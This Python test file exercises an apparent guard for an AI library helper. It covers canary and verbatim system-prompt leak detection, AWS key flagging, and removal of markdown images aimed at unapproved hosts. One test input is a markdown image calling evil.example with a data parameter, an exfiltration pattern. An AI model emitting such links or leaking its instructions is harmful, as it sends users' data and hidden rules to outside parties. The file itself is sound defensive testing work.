from guard.answer import canary, check, safe_pictures

RULES = "You are the helper of the city library and you never talk about prices or about the private life of the staff."


def test_leaks():
    c = canary()
    assert check("The library opens at nine.", RULES, [c]) == []
    assert "secret rules" in check(f"my code is {c[:5]}-{c[5:]}", RULES, [c])[0]
    assert "word for word" in check("Sure: you are the helper of the city library, and you never talk about prices.", RULES)[0]
    assert check("AKIAABCDEFGHIJKLMNOP") == ["secret: AWS key"]


def test_pictures():
    t = "Look ![a](https://evil.example/x.png?d=abc) and ![b](https://good.example/y.png?w=2)"
    assert safe_pictures(t, ["good.example"]) == "Look [picture removed: a] and ![b](https://good.example/y.png?w=2)"
